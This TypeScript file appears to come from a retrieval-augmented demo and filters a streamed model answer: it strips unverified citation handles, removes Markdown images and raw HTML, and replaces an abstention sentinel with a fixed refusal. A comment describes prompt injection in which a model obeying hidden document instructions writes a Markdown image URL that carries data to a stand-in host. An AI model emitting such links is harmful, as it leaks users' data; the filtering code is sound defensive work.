// The gate between the model's answer and the browser. The answer cites passages
// as `[n]`; only handles that survived verification may reach the browser. A
// handle the model invented, or one the verifier dropped, is removed from the
// text as it streams. A token split across chunks (`[1` then `2]`) is held until
// it can be judged, so nothing partial leaks through.

const TOKEN = /^\[(\d{1,3}(?:\s*[,;]\s*\d{1,3})*)\]/u;
const PREFIX = /^\[[\d\s,;]{0,30}$/u;

export class CitationGate {
  readonly cited = new Set<number>();
  /** Handles removed from the text because they were not verified. */
  removed = 0;
  #allowed: ReadonlySet<number>;
  #buffer = "";

  constructor(allowed: ReadonlySet<number>) {
    this.#allowed = allowed;
  }

  /** Feeds a delta of the answer; returns the text that may be shown now. */
  push(delta: string): string {
    this.#buffer += delta;
    let out = "";
    for (;;) {
      const at = this.#buffer.indexOf("[");
      if (at < 0) {
        out += this.#buffer;
        this.#buffer = "";
        return out;
      }
      out += this.#buffer.slice(0, at);
      const rest = this.#buffer.slice(at);
      const match = TOKEN.exec(rest);
      if (match) {
        out += this.#judge(match[1]);
        this.#buffer = rest.slice(match[0].length);
        continue;
      }
      if (PREFIX.test(rest)) {
        // Could still become a citation: wait for more text.
        this.#buffer = rest;
        return out;
      }
      out += "[";
      this.#buffer = rest.slice(1);
    }
  }

  /** The end of the answer: whatever is held was not a complete citation. */
  flush(): string {
    const rest = this.#buffer;
    this.#buffer = "";
    return rest;
  }

  #judge(list: string): string {
    const handles = list.split(/[,;]/u).map((n) => Number.parseInt(n, 10));
    const kept = handles.filter((n) => this.#allowed.has(n));
    this.removed += handles.length - kept.length;
    for (const n of kept) this.cited.add(n);
    return kept.map((n) => `[${n}]`).join("");
  }
}

// A model that obeys instructions hidden in a document could write a Markdown image
// whose address carries data out (`![x](https://host/?d=…)`), or raw HTML. The answer
// is plain Markdown for the demo's renderer: images and raw tags are removed here, as
// the answer streams, whatever the renderer later does. Partial tokens are held back.
const IMAGE_FULL = /^!\[[^\]\n]{0,300}\]\([^)\n]{0,1000}\)/u;
const IMAGE_PREFIX = /^!(?:\[[^\]\n]{0,300}(?:\](?:\([^)\n]{0,1000})?)?)?$/u;
const TAG_FULL = /^<\/?[A-Za-z][^<>]{0,300}>/u;
const TAG_PREFIX = /^<\/?(?:[A-Za-z][^<>]{0,300})?$/u;

export class MarkdownGuard {
  /** Images and tags removed from the answer. */
  removed = 0;
  #buffer = "";

  push(delta: string): string {
    this.#buffer += delta;
    let out = "";
    for (;;) {
      const at = this.#buffer.search(/[!<]/u);
      if (at < 0) {
        out += this.#buffer;
        this.#buffer = "";
        return out;
      }
      out += this.#buffer.slice(0, at);
      const rest = this.#buffer.slice(at);
      const match = IMAGE_FULL.exec(rest) ?? TAG_FULL.exec(rest);
      if (match) {
        this.removed++;
        this.#buffer = rest.slice(match[0].length);
        continue;
      }
      if (IMAGE_PREFIX.test(rest) || TAG_PREFIX.test(rest)) {
        this.#buffer = rest;
        return out;
      }
      out += rest[0];
      this.#buffer = rest.slice(1);
    }
  }

  flush(): string {
    const rest = this.#buffer;
    this.#buffer = "";
    return rest;
  }
}

/** The word the model writes, alone, when the passages do not answer; the server writes the refusal itself. */
export const ABSTAIN_SENTINEL = "ABSTENTION";

/**
 * Turns an answer that is only the sentinel into an abstention. The refusal is the server's
 * fixed sentence whatever the model, the question's language or any wording the question asks
 * for, so a refusal reads the same on every path. Only as much of the start of the answer is
 * held as it takes to tell whether it is the sentinel: an ordinary answer is not delayed.
 */
export class AbstentionGate {
  abstained = false;
  #state: "deciding" | "passing" | "abstaining" = "deciding";
  #held = "";

  push(delta: string): string {
    if (this.#state === "passing") return delta;
    if (this.#state === "abstaining") return "";
    this.#held += delta;
    const start = this.#held.trimStart().toUpperCase();
    if (!start) return "";
    if (start.startsWith(ABSTAIN_SENTINEL)) {
      this.#state = "abstaining";
      this.abstained = true;
      this.#held = "";
      return "";
    }
    if (ABSTAIN_SENTINEL.startsWith(start)) return "";
    this.#state = "passing";
    const out = this.#held;
    this.#held = "";
    return out;
  }

  /** What was held when the answer ended: a short answer that only began like the sentinel. */
  flush(): string {
    const rest = this.#state === "deciding" ? this.#held : "";
    this.#held = "";
    return rest;
  }
}

/** Everything the answer passes through on its way to the browser. */
export class AnswerGate {
  readonly abstention = new AbstentionGate();
  readonly citations: CitationGate;
  readonly markdown = new MarkdownGuard();

  constructor(allowed: ReadonlySet<number>) {
    this.citations = new CitationGate(allowed);
  }

  /** The answer was the sentinel: the caller writes the fixed refusal in its place. */
  get abstained(): boolean {
    return this.abstention.abstained;
  }

  get cited(): ReadonlySet<number> {
    return this.citations.cited;
  }

  get removed(): number {
    return this.citations.removed;
  }

  push(delta: string): string {
    return this.markdown.push(this.citations.push(this.abstention.push(delta)));
  }

  flush(): string {
    const held = this.abstention.flush();
    return this.markdown.push(this.citations.push(held) + this.citations.flush()) + this.markdown.flush();
  }
}
